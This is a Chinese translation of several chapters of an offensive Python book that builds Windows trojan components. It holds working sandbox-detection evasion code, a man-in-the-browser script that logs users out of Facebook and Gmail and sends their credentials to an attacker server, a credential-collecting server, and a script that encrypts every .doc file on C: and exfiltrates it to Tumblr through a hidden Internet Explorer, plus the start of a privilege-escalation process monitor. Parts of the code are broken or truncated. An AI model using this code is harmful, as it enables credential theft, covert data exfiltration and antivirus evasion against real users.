越来越多的杀毒软件解决方案采用某种形式的沙箱来确定可疑样本的行为。无论这个沙箱是运行在网络边界（这正变得越来越流行），还是运行在目标机器本身，我们都必须尽力避免向目标网络上的任何防御措施暴露我们的意图。我们可以使用一些指标来尝试确定我们的木马是否在沙箱内执行。我们将监控目标机器最近的用户输入，包括按键和鼠标点击。

然后我们将添加一些基本的智能来检测按键、鼠标点击和双击。我们的脚本还将尝试确定沙箱操作员是否在重复发送输入（即，可疑的快速连续鼠标点击），以尝试应对基本的沙箱检测方法。我们将比较用户最后一次与机器交互的时间与机器已运行的时间，这应该能让我们很好地了解我们是否在沙箱内。一台典型的机器在一天中的某个时间点自启动以来会有许多交互，而沙箱环境通常没有用户交互，因为沙箱通常用作自动化的恶意软件分析技术。

然后我们可以决定是否继续执行。让我们开始编写一些沙箱检测代码。打开`sandbox_detect.py`并放入以下代码：

```
import ctypes
import random
import time
import sys

user32   = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

keystrokes      = 0
mouse_clicks    = 0
double_clicks   = 0
```

这些是我们将用来跟踪鼠标点击总数、双击总数和按键总数的主要变量。稍后，我们还将查看鼠标事件的时间。现在让我们创建并测试一些代码，用于检测系统已运行多长时间以及距离上次用户输入已过去多长时间。将以下函数添加到你的*sandbox_detect.py*脚本中：

```
class LASTINPUTINFO(ctypes.Structure):
    _fields_ = [("cbSize", ctypes.c_uint),
                ("dwTime", ctypes.c_ulong)
                ]

def get_last_input():

    struct_lastinputinfo = LASTINPUTINFO()
    struct_lastinputinfo.cbSize = ctypes.sizeof(LASTINPUTINFO)

    # 获取最后注册的输入
    user32.GetLastInputInfo(ctypes.byref(struct_lastinputinfo))

    # 现在确定机器已运行多长时间
    run_time = kernel32.GetTickCount()

    elapsed = run_time - struct_lastinputinfo.dwTime

    print "[*] It's been %d milliseconds since the last input event." % \
        elapsed

    return elapsed

# 测试代码，在此段落后删除！
while True:
    get_last_input()
    time.sleep(1)
```

我们定义了一个LASTINPUTINFO结构，它将保存系统上检测到最后一个输入事件的时间戳（以毫秒为单位）。请注意，在调用之前，你必须将`cbSize`❶变量初始化为结构的大小。然后我们调用`GetLastInputInfo`❷函数，该函数用时间戳填充我们的`struct_lastinputinfo.dwTime`字段。下一步是使用`GetTickCount`❸函数调用来确定系统已运行多长时间。最后的小代码片段❹是简单的测试代码，你可以运行脚本，然后移动鼠标或按键盘上的键，看看这段新代码的实际效果。

接下来，我们将为这些用户输入值定义阈值。但首先值得注意的是，系统总运行时间和最后检测到的用户输入事件也可能与你特定的植入方法相关。例如，如果你知道你只使用网络钓鱼策略进行植入，那么用户很可能必须点击或执行某些操作才能被感染。这意味着在一两分钟内，你会看到用户输入。如果由于某种原因你看到机器已运行10分钟，而最后检测到的输入是10分钟前，那么你很可能在一个尚未处理任何用户输入的沙箱内。这些判断都是拥有一个良好、稳定工作的木马的一部分。

同样的技术对于轮询系统以查看用户是否空闲也很有用，因为你可能只希望在用户积极使用机器时才开始截屏，同样，你可能只希望在用户似乎离线时才传输数据或执行其他任务。你也可以，例如，随时间对用户进行建模，以确定他们通常在线的日期和时间。

让我们删除最后三行测试代码，并添加一些额外的代码来查看按键和鼠标点击。这次我们将使用纯ctypes解决方案，而不是PyHook方法。你也可以轻松地使用PyHook来实现此目的，但在你的工具箱中有几种不同的技巧总是有帮助的，因为每种杀毒软件和沙箱技术都有自己发现这些技巧的方法。让我们开始编码：

```
def get_key_press():
    global mouse_clicks
    global keystrokes

    for i in range(0,0xff):
        if user32.GetAsyncKeyState(i) == -32767:
            # 0x1是左键点击的代码
            if i == 0x1:
                mouse_clicks += 1
                return time.time()
            elif i > 32 and i < 127:
                keystrokes += 1

    return None
```

这个简单的函数告诉我们鼠标点击的数量、鼠标点击的时间以及目标发出的按键次数。它通过遍历有效输入键的范围❶来工作；对于每个键，我们使用`GetAsyncKeyState`❷函数调用检查该键是否被按下。如果检测到该键被按下，我们检查它是否是`0x1`❸，这是左键点击的虚拟键码。我们增加鼠标点击总数并返回当前时间戳，以便稍后执行时间计算。我们还检查键盘上是否有ASCII按键❹，如果有，我们只需增加检测到的按键总数。现在让我们将这些函数的结果组合到我们的主要沙箱检测循环中。将以下代码添加到*sandbox_detect.py*：

```
def detect_sandbox():
    global mouse_clicks
    global keystrokes

    max_keystrokes = random.randint(10,25)
    max_mouse_clicks = random.randint(5,25)
```

double_clicks = 0
max_double_clicks = 10
double_click_threshold = 0.250 # 单位：秒
first_double_click = None

average_mousetime = 0
max_input_threshold = 30000 # 单位：毫秒

previous_timestamp = None
detection_complete = False

last_input = get_last_input()

# 如果达到阈值，我们就退出
if last_input >= max_input_threshold:
    sys.exit(0)

while not detection_complete:
    keypress_time = get_key_press()

    if keypress_time is not None and previous_timestamp is not None:

        # 计算两次点击之间的时间间隔
        elapsed = keypress_time - previous_timestamp

        # 用户进行了双击
        if elapsed <= double_click_threshold:
            double_clicks += 1

            if first_double_click is None:

                # 记录第一次双击的时间戳
                first_double_click = time.time()

            else:

                if double_clicks == max_double_clicks:
                    if keypress_time - first_double_click <= \
                        (max_double_clicks * double_click_threshold):
                        sys.exit(0)

        # 我们确认有足够的用户输入
        if keystrokes >= max_keystrokes and double_clicks >= max_\
            double_clicks and mouse_clicks >= max_mouse_clicks:

            return

        previous_timestamp = keypress_time

    elif keypress_time is not None:
        previous_timestamp = keypress_time

detect_sandbox()
print "We are ok!"

好的。请注意上面代码块中的缩进！我们首先定义一些变量❶来跟踪鼠标点击的时间，以及一些阈值，这些阈值决定了在认为程序运行在沙箱之外之前，我们对多少次按键或鼠标点击感到满意。我们每次运行都会随机化这些阈值，但你当然可以根据自己的测试设置自己的阈值。

然后我们检索自系统记录到某种形式的用户输入以来经过的时间❷，如果我们觉得距离上次输入的时间太长（基于之前提到的感染方式），我们就会退出，木马程序就会终止。在这里，你也可以选择不终止，而是执行一些无害的操作，例如读取随机的注册表项或检查文件。通过这个初始检查后，我们进入主要的按键和鼠标点击检测循环。

我们首先检查按键或鼠标点击❸，我们知道如果函数返回一个值，那就是鼠标点击发生的时间戳。接下来我们计算鼠标点击之间经过的时间❹，然后将其与我们的阈值❺进行比较，以确定是否为双击。除了双击检测，我们还在观察沙箱操作员是否正在向沙箱中流式传输点击事件❻，试图欺骗沙箱检测技术。例如，在典型的计算机使用中，连续看到100次双击会相当奇怪。如果达到了最大双击次数并且它们是快速连续发生的❼，我们就会退出。我们的最后一步是查看我们是否通过了所有检查，并达到了最大点击次数、按键次数和双击次数❽；如果是这样，我们就跳出沙箱检测函数。

我鼓励你调整和尝试这些设置，并添加额外的功能，例如虚拟机检测。跟踪几台你拥有的计算机（我指的是拥有——不是你黑进去的！）的典型使用情况，包括鼠标点击、双击和按键，看看你认为的“最佳点”在哪里，这可能是值得的。根据你的目标，你可能需要更偏执的设置，或者你可能根本不关心沙箱检测。使用你在本章中开发的工具可以作为你木马程序中部署的功能基础层，并且由于我们木马框架的模块化，你可以选择部署其中任何一个。

# 9

## 与 Internet Explorer 的趣味互动

Windows COM 自动化有许多实际用途，从与基于网络的服务交互到将 Microsoft Excel 电子表格嵌入你自己的应用程序。从 XP 开始的所有 Windows 版本都允许你将 Internet Explorer COM 对象嵌入应用程序，我们将在本章中利用这一能力。使用原生的 IE 自动化对象，我们将创建一个类似浏览器中间人攻击的方式，可以在用户与网站交互时窃取其凭据。我们将使这种凭据窃取攻击具有可扩展性，以便可以收割多个目标网站。最后一步将使用 Internet Explorer 作为从目标系统窃取数据的手段。我们将包含一些公钥加密来保护窃取的数据，以便只有我们才能解密它。

你说 Internet Explorer？尽管如今像 Google Chrome 和 Mozilla Firefox 这样的浏览器更受欢迎，但大多数企业环境仍然使用 Internet Explorer 作为其默认浏览器。当然，你无法从 Windows 系统中移除 Internet Explorer——因此这种技术应该始终可用于你的 Windows 木马。

### 浏览器中间人（某种程度上）

浏览器中间人（MitB）攻击自新千年之交就已存在。它们是经典中间人攻击的一种变体。恶意软件不是在通信中间活动，而是将自己安装在不知情的目标浏览器中，窃取凭据或敏感信息。大多数这类恶意软件（通常称为*浏览器辅助对象*）会将自己插入浏览器或以其他方式注入代码，以便能够操纵浏览器进程本身。随着浏览器开发者对这些技术变得警觉，以及杀毒软件厂商越来越多地寻找这种行为，我们必须变得更加狡猾。通过利用 Internet Explorer 的原生 COM 接口，我们可以控制任何 IE 会话，以获取社交网站或电子邮件登录的凭据。你当然可以扩展此逻辑来更改用户密码或使用其登录会话执行交易。根据你的目标，你还可以将此技术与你的键盘记录器模块结合使用，以强制他们重新向网站认证，同时你捕获按键。

我们将从一个简单的示例开始，该示例将监视用户浏览 Facebook 或 Gmail，使其退出登录，然后修改登录表单，将他们的用户名和密码发送到*我们*控制的 HTTP 服务器。然后，我们的 HTTP 服务器将简单地将他们重定向回真实的登录页面。

如果你曾经做过任何 JavaScript 开发，你会注意到与 IE 交互的 COM 模型非常相似。我们选择 Facebook 和 Gmail 作为目标，是因为企业用户有一个糟糕的习惯，即重复使用密码并将这些服务用于业务（特别是将工作邮件转发到 Gmail，使用 Facebook 聊天与同事交流等）。让我们打开 *mitb.py* 并输入以下代码：

```
import win32com.client
import time
import urlparse
import urllib

data_receiver = "http://localhost:8080/"

target_sites = {}
target_sites["www.facebook.com"] = \
    {"logout_url" : None,
     "logout_form" : "logout_form",
     "login_form_index": 0,
     "owned" : False}

target_sites["accounts.google.com"] = \
    {"logout_url" : "https://accounts.google.com/Logout?hl=en&continue=https://accounts.google.com/ServiceLogin%3Fservice%3Dmail",
     "logout_form" : None,
     "login_form_index" : 0,
     "owned" : False}
```

```
# 为多个 Gmail 域名使用相同的目标
target_sites["www.gmail.com"] = target_sites["accounts.google.com"]
target_sites["mail.google.com"] = target_sites["accounts.google.com"]

clsid='{9BA05972-F6A8-11CF-A442-00A0C90A8F39}'

❸ windows = win32com.client.Dispatch(clsid)
```

这些是我们（某种程度上的）浏览器中间人攻击的组成部分。我们将 data_receiver❶ 变量定义为将从目标网站接收凭据的 Web 服务器。这种方法风险更大，因为精明的用户可能会看到重定向发生，因此作为未来的作业项目，你可以考虑通过图像标签或其他看起来不那么可疑的方式，从 DOM 中拉取 cookie 或推送存储的凭据。然后我们设置一个目标网站字典❷，我们的攻击将支持这些网站。字典成员如下：logout_url 是我们可以通过 GET 请求重定向以强制用户注销的 URL；logout_form 是我们可以提交以强制注销的 DOM 元素；login_form_index 是目标域 DOM 中包含我们将修改的登录表单的相对位置；owned 标志告诉我们是否已经从目标网站捕获了凭据，因为我们不想一直强制他们重复登录，否则目标可能会怀疑出了什么问题。然后我们使用 Internet Explorer 的类 ID 并实例化 COM 对象❸，这使我们可以访问当前运行的所有 Internet Explorer 标签页和实例。

现在我们已经建立了支持结构，让我们创建攻击的主循环：

```
while True:

    ❶ for browser in windows:

        url = urlparse.urlparse(browser.LocationUrl)

        ❷ if url.hostname in target_sites:

            ❸ if target_sites[url.hostname]["owned"]:
                continue

            # 如果有 URL，我们可以直接重定向
            ❹ if target_sites[url.hostname]["logout_url"]:
                browser.Navigate(target_sites[url.hostname]["logout_url"])
                wait_for_browser(browser)

            else:

                # 检索文档中的所有元素
                ❺ full_doc = browser.Document.all

                # 迭代，寻找注销表单
                for i in full_doc:
```

try:
    # 查找登出表单并提交
    if i.id == target_sites[url.hostname]["logout_form"]:
        i.submit()
        wait_for_browser(browser)

except:
    pass

# 现在我们修改登录表单
try:
    login_index = target_sites[url.hostname]["login_form_index"]
    login_page = urllib.quote(browser.LocationUrl)
    browser.Document.forms[login_index].action = "%s%s" % (data_receiver, login_page)
    target_sites[url.hostname]["owned"] = True

except:
    pass
time.sleep(5)

这是我们的主循环，用于监控目标浏览器会话中我们希望获取凭据的网站。我们首先遍历所有当前运行的 Internet Explorer 对象；这包括现代 IE 中的活动标签页。如果我们发现目标正在访问我们预定义的某个网站，就可以开始攻击的主要逻辑。第一步是确定我们是否已经对该网站执行过攻击；如果是，我们就不会再次执行。（这样做有一个缺点：如果用户没有正确输入密码，你可能会错过他们的凭据；我将我们简化的解决方案作为作业，留待改进。）

然后我们测试目标网站是否有一个我们可以重定向到的简单登出 URL，如果有，我们就强制浏览器执行重定向。如果目标网站（如 Facebook）要求用户提交表单来强制登出，我们就开始遍历 DOM，当我们发现注册到登出表单的 HTML 元素 ID 时，就强制提交该表单。在用户被重定向到登录表单后，我们将表单的端点修改为将用户名和密码发送到我们控制的服务器，然后等待用户执行登录操作。请注意，我们将目标网站的主机名附加到我们收集凭据的 HTTP 服务器 URL 的末尾。这样我们的 HTTP 服务器就知道在收集凭据后将浏览器重定向到哪个网站。

你会注意到上面几处引用了 `wait_for_browser` 函数，这是一个简单的函数，用于等待浏览器完成操作，例如导航到新页面或等待页面完全加载。现在让我们通过在脚本主循环上方插入以下代码来添加此功能：

```
def wait_for_browser(browser):

    # 等待浏览器完成页面加载
    while browser.ReadyState != 4 and browser.ReadyState != "complete":
        time.sleep(0.1)

    return
```

非常简单。我们只是在允许脚本的其余部分继续执行之前，等待 DOM 完全加载。这使我们能够仔细安排任何 DOM 修改或解析操作的时间。

### 创建服务器

既然我们已经设置了攻击脚本，让我们创建一个非常简单的 HTTP 服务器来收集提交的凭据。打开一个名为 *cred_server.py* 的新文件，并输入以下代码：

```
import SimpleHTTPServer
import SocketServer
import urllib

class CredRequestHandler(SimpleHTTPServer.SimpleHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        creds = self.rfile.read(content_length).decode('utf-8')
        print creds
        site = self.path[1:]
        self.send_response(301)
        self.send_header('Location',urllib.unquote(site))
        self.end_headers()

server = SocketServer.TCPServer(('0.0.0.0', 8080), CredRequestHandler)
server.serve_forever()
```

这段简单的代码是我们专门设计的 HTTP 服务器。我们使用 IP、端口和 `CredRequestHandler` 类 ❻ 来初始化基础 `TCPServer` 类，该类将负责处理 HTTP POST 请求。当我们的服务器收到来自目标浏览器的请求时，我们读取 `Content-Length` 头 ❶ 以确定请求的大小，然后读取请求的内容 ❷ 并将其打印出来 ❸。然后我们解析出来源网站（Facebook、Gmail 等） ❹，并强制目标浏览器重定向 ❺ 回到目标网站的主页。你可以在这里添加的一个额外功能是，每次收到凭据时给自己发送一封电子邮件，这样你就可以在用户有机会更改密码之前尝试使用目标的凭据登录。让我们试运行一下。

### 测试运行

启动一个新的 IE 实例，并在单独的窗口中运行你的 `mitb.py` 和 `cred_server.py` 脚本。你可以先测试浏览各种网站，以确保你没有看到任何异常行为，这是不应该发生的。现在浏览到 Facebook 或 Gmail 并尝试登录。在你的 `cred_server.py` 窗口中，你应该会看到类似以下的内容，以 Facebook 为例：

```
C:\>python.exe cred_server.py
lsd=AVog7IRe&email=justin@nostarch.com&pass=pythonrocks&default_persistent=0&~timezone=180&lgnrnd=200229_SsTf&lgnjs=1394593356&locale=en_US
localhost - - [12/Mar/2014 00:03:50] "POST /www.facebook.com HTTP/1.1" 301 -
```

你可以清楚地看到凭据到达，以及服务器将浏览器重定向回主登录屏幕。当然，你也可以执行一个测试，让 Internet Explorer 运行并且你已经登录到 Facebook；然后尝试运行你的 `mitb.py` 脚本，你可以看到它如何强制登出。既然我们可以通过这种方式获取用户的凭据，让我们看看如何生成 IE 来帮助从目标网络中窃取信息。

### 用于数据窃取的 IE COM 自动化

获得对目标网络的访问只是战斗的一部分。为了利用你的访问权限，你需要能够将文档、电子表格或其他数据片段从目标系统中窃取出去。根据现有的防御机制，攻击的这最后一部分可能被证明是棘手的。可能存在本地或远程系统（或两者的组合）来验证打开远程连接的进程，以及这些进程是否应该能够发送信息或在内部网络之外发起连接。我的加拿大安全研究员同行 Karim Nathoo 指出，IE COM 自动化有一个极好的好处，即使用 `Iexplore.exe` 进程（通常受信任且在白名单中）来将信息从网络中窃取出去。

我们将创建一个 Python 脚本，该脚本首先在本地文件系统中搜索 Microsoft Word 文档。当遇到文档时，脚本将使用公钥加密对其进行加密。¹ 文档加密后，我们将自动化将加密文档发布到 `tumblr.com` 上博客的过程。这将使我们能够将文档死投递，并在需要时检索它，而其他人无法解密它。通过使用像 Tumblr 这样的受信任站点，我们还应该能够绕过防火墙或代理可能设置的任何黑名单，否则这些黑名单可能会阻止我们将文档发送到我们控制的 IP 地址或 Web 服务器。让我们首先将一些支持函数放入我们的数据窃取脚本中。打开 *ie_exfil.py* 并输入以下代码：

```
import win32com.client
import os
import fnmatch
import time
import random
import zlib

from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP

doc_type    = ".doc"
username    = "jms@bughunter.ca"
password    = "justinBHP2014"

public_key = ""

def wait_for_browser(browser):

    # 等待浏览器完成页面加载
    while browser.ReadyState != 4 and browser.ReadyState != "complete":
        time.sleep(0.1)

    return
```

我们只创建了导入、我们将搜索的文档类型、我们的 Tumblr 用户名和密码，以及我们公钥的占位符，我们稍后会生成它。现在让我们添加加密例程，以便我们可以加密文件名和文件内容。

```
def encrypt_string(plaintext):

    chunk_size = 256
    print "Compressing: %d bytes" % len(plaintext)
    plaintext = zlib.compress(plaintext)

    print "Encrypting %d bytes" % len(plaintext)

    rsakey = RSA.importKey(public_key)
    rsakey = PKCS1_OAEP.new(rsakey)

    encrypted = ""
    offset    = 0
```

> 1. Python 包 PyCrypto 可以从 http://www.voidspace.org.uk/python/modules.shtml#pycrypto/ 安装。

### 初步测试

这段代码包含许多组件，但使用起来相当简单。只需在Windows主机上运行你的*ie_exfil.py*脚本，并等待它提示已成功发布到Tumblr。如果你让Internet Explorer保持可见，你应该能观察到整个过程。完成后，你应该可以浏览到你的Tumblr页面，并看到类似图9-1所示的内容。

我们的`encrypt_post`函数负责接收文件名，并返回加密后的文件名以及以base64编码格式表示的加密文件内容。我们首先调用主要的处理函数`encrypt_string`⑥，传入目标文件的文件名，该文件名将成为我们Tumblr博客文章的标题。`encrypt_string`函数的第一步是对文件应用zlib压缩①，然后使用我们生成的公钥设置RSA公钥加密对象②。接着，我们开始循环处理文件内容③，并以256字节为块进行加密，这是使用PyCrypto进行RSA加密的最大块大小。当我们遇到文件的最后一块④时，如果其长度不足256字节，我们会用空格填充，以确保能够成功加密并在另一端解密。在构建完整的密文字符串后，我们对其进行base64编码⑤，然后返回。我们使用base64编码是为了能够毫无问题或奇怪的编码问题地将其发布到我们的Tumblr博客。

现在我们已经设置好了加密例程，让我们开始添加处理登录和导航Tumblr仪表板的逻辑。不幸的是，在网页上查找UI元素没有快速简便的方法：我花了30分钟使用Google Chrome及其开发者工具来检查我需要交互的每个HTML元素。

还值得注意的是，通过Tumblr的设置页面，我将编辑模式切换为纯文本，这禁用了他们烦人的基于JavaScript的编辑器。如果你希望使用不同的服务，那么你也必须找出所需的确切时间、DOM交互和HTML元素——幸运的是，Python使得自动化部分变得非常容易。让我们添加更多代码！

```python
def random_sleep():
    time.sleep(random.randint(5,10))
    return

def login_to_tumblr(ie):
    # retrieve all elements in the document
    full_doc = ie.Document.all

    # iterate looking for the login form
    for i in full_doc:
        if i.id == "signup_email":
            i.setAttribute("value",username)
        elif i.id == "signup_password":
            i.setAttribute("value",password)

    random_sleep()

    # you can be presented with different home pages
    if ie.Document.forms[0].id == "signup_form":
        ie.Document.forms[0].submit()
    else:
        ie.Document.forms[1].submit()
    except IndexError, e:
        pass

    random_sleep()

    # the login form is the second form on the page
    wait_for_browser(ie)

    return
```

我们创建了一个名为`random_sleep`❶的简单函数，它将休眠一段随机时间；这是为了允许浏览器执行那些可能不会向DOM发送完成事件的任务。它也使浏览器看起来更像人类操作。我们的`login_to_tumblr`函数首先检索DOM中的所有元素❷，并查找电子邮件和密码字段❸，将它们设置为我们提供的凭据（别忘了注册一个账户）。Tumblr每次访问可能会呈现略有不同的登录屏幕，因此接下来的代码❹只是尝试找到登录表单并相应地提交它。执行此代码后，我们现在应该已登录到Tumblr仪表板，并准备好发布一些信息。现在让我们添加那段代码。

```python
def post_to_tumblr(ie,title,post):

    full_doc = ie.Document.all

    for i in full_doc:
        if i.id == "post_one":
            i.setAttribute("value",title)
            title_box = i
            i.focus()
        elif i.id == "post_two":
            i.setAttribute("innerHTML",post)
            print "Set text area"
            i.focus()
        elif i.id == "create_post":
            print "Found post button"
            post_form = i
            i.focus()

    # move focus away from the main content box
    random_sleep()
    title_box.focus()
    random_sleep()

    # post the form
    post_form.children[0].click()
    wait_for_browser(ie)

    random_sleep()

    return
```

到目前为止，这些代码看起来都不应该很新。我们只是在DOM中搜索，找到发布博客文章标题和正文的位置。`post_to_tumblr`函数只接收浏览器实例以及要发布的加密文件名和文件内容。一个小技巧（通过观察Chrome开发者工具学到的）❶是，我们必须将焦点从帖子的主要内容部分移开，这样Tumblr的JavaScript才会启用“发布”按钮。当你将此技术应用于其他网站时，记下这些微妙的小技巧很重要。现在我们可以登录并发布到Tumblr了，让我们为脚本添加最后的修饰。

```python
def exfiltrate(document_path):

    ❶ ie = win32com.client.Dispatch("InternetExplorer.Application")
    ❷ ie.Visible = 1

    # head to tumblr and login
    ie.Navigate("http://www.tumblr.com/login")
    wait_for_browser(ie)

    print "Logging in..."
    login_to_tumblr(ie)
    print "logged in...navigating"

    ie.Navigate("https://www.tumblr.com/new/text")
    wait_for_browser(ie)

    # encrypt the file
    title,body = encrypt_post(document_path)

    print "Creating new post..."
    post_to_tumblr(ie,title,body)
    print "Posted!"

    # destroy the IE instance
    ie.Quit()
    ie = None

    return
```

```python
# main loop for document discovery
# NOTE: no tab for first line of code below
for parent, directories, filenames in os.walk("C:"):
    for filename in fnmatch.filter(filenames,"*%s" % doc_type):
        document_path = os.path.join(parent,filename)
        print "Found: %s" % document_path
        exfiltrate(document_path)
        raw_input("Continue?")
```

我们的`exfiltrate`函数是我们为每个想要存储在Tumblr上的文档调用的函数。它首先创建一个新的InternetExplorer COM对象实例❶——而巧妙之处在于，你可以设置进程是否可见❷。为了调试，将其设置为1，但为了最大程度的隐蔽性，你肯定想将其设置为0。例如，如果你的木马检测到其他活动正在进行，这非常有用；在这种情况下，你可以开始窃取文档，这可能有助于进一步将你的活动与用户的活动混合在一起。在调用我们所有的辅助函数之后，我们只需终止IE实例❸并返回。我们脚本的最后一部分❹负责遍历目标系统上的C:\驱动器，并尝试匹配我们预设的文件扩展名（本例中为.doc）。每次找到一个文件，我们就将该文件的完整路径传递给我们的`exfiltrate`函数。

现在我们的主代码已经准备就绪，我们需要创建一个快速而粗糙的RSA密钥生成脚本，以及一个解密脚本，我们可以用它来粘贴一段加密的Tumblr文本并检索明文。让我们从打开*keygen.py*并输入以下代码开始：

```python
from Crypto.PublicKey import RSA

new_key = RSA.generate(2048, e=65537)
public_key = new_key.publickey().exportKey("PEM")
private_key = new_key.exportKey("PEM")

print public_key
print private_key
```

没错——Python就是这么强大，我们可以在几行代码中完成。这段代码输出一个私钥和公钥对。将公钥复制到你的*ie_exfil.py*脚本中。然后打开一个新的Python文件*decryptor.py*，并输入以下代码（将私钥粘贴到`private_key`变量中）：

```python
import zlib
import base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP

private_key = "###PASTE PRIVATE KEY HERE###"

❶ rsakey = RSA.importKey(private_key)
rsakey = PKCS1_OAEP.new(rsakey)

chunk_size= 256
offset    = 0
decrypted = ""
❷ encrypted = base64.b64decode(encrypted)

while offset < len(encrypted):
❸     decrypted += rsakey.decrypt(encrypted[offset:offset+chunk_size])
    offset += chunk_size

# now we decompress to original
❹ plaintext = zlib.decompress(decrypted)

print plaintext
```

完美！我们只需用私钥实例化我们的RSA类❶，然后不久之后，我们对从Tumblr获取的编码数据块进行base64解码❷。与我们的编码循环类似，我们只需获取256字节的块❸并解密它们，逐步构建我们原始的明文字符串。最后一步❹是解压缩有效负载，因为我们在另一端预先压缩了它。

# 10

## Windows 权限提升

假设你已经成功渗透进一个资源丰富的 Windows 网络环境。也许你利用了远程堆溢出漏洞，或者通过网络钓鱼进入了该网络。现在是时候开始寻找提升权限的方法了。如果你已经是 SYSTEM 或 Administrator 权限，你可能希望掌握多种获取这些权限的方法，以防补丁更新周期导致你的访问权限失效。同时，手头备有一份权限提升方法清单也很重要，因为某些企业运行的软件可能在你自己的环境中难以分析，而且你可能直到进入规模或构成相似的企业时才会遇到这些软件。在典型的权限提升场景中，你通常会利用编码不良的驱动程序或 Windows 内核原生问题，但如果你使用质量低劣的漏洞利用程序，或者在利用过程中出现问题，就可能导致系统不稳定。我们将探讨一些在 Windows 上获取提升权限的其他方法。

大型企业的系统管理员通常会设置计划任务或服务，这些任务会执行子进程或运行 VBScript、PowerShell 脚本以实现任务自动化。同样，供应商也经常内置自动化任务，其行为方式类似。我们将尝试利用高权限进程处理文件或执行二进制文件的机会，这些文件或二进制文件可由低权限用户写入。在 Windows 上尝试提升权限的方法数不胜数，我们仅介绍其中几种。然而，一旦你理解了这些核心概念，就可以扩展你的脚本，开始探索 Windows 目标系统中其他隐秘的角落。

我们将首先学习如何应用 Windows WMI 编程来创建一个灵活的接口，用于监控新进程的创建。我们收集有用的数据，例如文件路径、创建进程的用户以及启用的权限。然后，我们的进程监控器会将所有文件路径传递给一个文件监控脚本，该脚本持续跟踪任何新创建的文件及其写入内容。这能告诉我们哪些文件正被高权限进程访问以及文件的位置。最后一步是拦截文件创建过程，以便我们可以注入脚本代码，让高权限进程执行命令 shell。整个过程的妙处在于它不涉及任何 API 钩子，因此可以避开大多数防病毒软件的检测。

### 安装先决条件

我们需要安装一些库来编写本章的工具。如果你遵循了本书开头的初始说明，那么 `easy_install` 应该已经准备就绪。如果没有，请参考第 1 章关于安装 `easy_install` 的说明。

在你的 Windows 虚拟机上的 *cmd.exe* shell 中执行以下命令：

```
C:\> easy_install pywin32 wmi
```

如果由于某种原因此安装方法对你无效，请直接从 *http://sourceforge.net/projects/pywin32/* 下载 PyWin32 安装程序。

接下来，你需要安装由我的技术审阅者 Dan Frisch 和 Cliff Janzen 为我编写的示例服务。这个服务模拟了我们在大型企业网络中发现的一组常见漏洞，有助于说明本章的示例代码。

1. 从以下地址下载 zip 文件：*http://www.nostarch.com/blackhatpython/bhpservice.zip*。
2. 使用提供的批处理脚本 *install_service.bat* 安装该服务。请确保在执行此操作时以管理员身份运行。

一切准备就绪，现在让我们开始有趣的部分吧！

### 创建进程监控器

我曾参与过一个名为 El Jefe 的 Immunity 项目，其核心是一个非常简单的进程监控系统，具有集中式日志记录功能 (http://eljefe.immunityinc.com/)。该工具旨在供安全防御方人员使用，以跟踪进程创建和恶意软件安装。有一天在咨询时，我的同事 Mark Wuergler 建议我们使用 El Jefe 作为轻量级机制，来监控目标 Windows 机器上以 SYSTEM 身份执行的进程。这将使我们能够洞察潜在的不安全文件处理或子进程创建。它奏效了，我们获得了众多权限提升漏洞，这些漏洞为我们打开了通往王国的大门。

原始 El Jefe 的主要缺点是它使用了一个 DLL，该 DLL 被注入到每个进程中，以拦截对所有形式的原生 `CreateProcess` 函数的调用。然后它使用命名管道与收集客户端通信，收集客户端再将进程创建的详细信息转发到日志服务器。问题在于，大多数防病毒软件也会钩住 `CreateProcess` 调用，因此要么它们将你视为恶意软件，要么当 El Jefe 与防病毒软件并行运行时会出现系统不稳定问题。我们将以无钩子的方式重新创建 El Jefe 的部分监控功能，并且这些功能将面向攻击技术而非监控。这应该使我们的监控具有可移植性，并使我们能够在激活防病毒软件的情况下无问题地运行。

### 使用 WMI 进行进程监控

WMI API 使程序员能够监控系统中的特定事件，并在这些事件发生时接收回调。我们将利用此接口，在每次创建进程时接收回调。当进程被创建时，我们将捕获一些对我们有用的信息：进程创建的时间、生成进程的用户、启动的可执行文件及其命令行参数、进程 ID 以及父进程 ID。这将向我们展示任何由更高权限账户创建的进程，特别是任何调用外部文件（如 VBScript 或批处理脚本）的进程。当我们获得所有这些信息后，我们还将确定进程令牌上启用了哪些权限。在某些罕见情况下，你会发现一些进程是以普通用户身份创建的，但被授予了额外的 Windows 权限，你可以利用这些权限。

让我们首先创建一个非常简单的监控脚本¹，提供基本的进程信息，然后在此基础上确定启用的权限。请注意，为了捕获由 SYSTEM 创建的高权限进程的信息，你需要以管理员身份运行你的监控脚本。让我们开始将以下代码添加到 *process_monitor.py* 中：

```python
import win32con
import win32api
import win32security

import wmi
import sys
import os


def log_to_file(message):
    fd = open("process_monitor_log.csv", "ab")
    fd.write("%s\r\n" % message)
    fd.close()

    return

# create a log file header
log_to_file("Time,User,Executable,CommandLine,PID,Parent PID,Privileges")

# instantiate the WMI interface
c = wmi.WMI()

# create our process monitor
process_watcher = c.Win32_Process.watch_for("creation")


while True:
    try:
        new_process = process_watcher()

        proc_owner  = new_process.GetOwner()
        proc_owner  = "%s\%s" % (proc_owner[0],proc_owner[2])
        create_date = new_process.CreationDate
        executable  = new_process.ExecutablePath
        cmdline     = new_process.CommandLine
        pid         = new_process.ProcessId
        parent_pid  = new_process.ParentProcessId

        privileges  = "N/A"

        process_log_message = "%s,%s,%s,%s,%s,%s,%s\r\n" % (create_date, proc_owner, executable, cmdline, pid, parent_pid, privileges)

        print process_log_message

        log_to_file(process_log_message)

    except:
        pass
```

我们首先实例化 WMI 类 ❶，然后指示它监视进程创建事件 ❷。通过查阅 Python WMI 文档，我们了解到可以监视进程创建或删除事件。如果你决定要密切监视进程事件，可以使用此操作，它会通知你进程经历的每一个事件。接着我们进入一个循环，该循环会阻塞，直到 `process_watcher` 返回一个新的进程事件 ❸。这个新的进程事件是一个名为 `Win32_Process`² 的 WMI 类，其中包含了我们所需的所有相关信息。该类的一个函数是 `GetOwner`，我们调用它 ❹ 来确定是谁启动了该进程，然后我们收集所有需要的进程信息，将其输出到屏幕并记录到文件中。

### 实际测试

让我们启动进程监控脚本，然后创建一些进程来看看输出效果。

```
C:\> python process_monitor.py

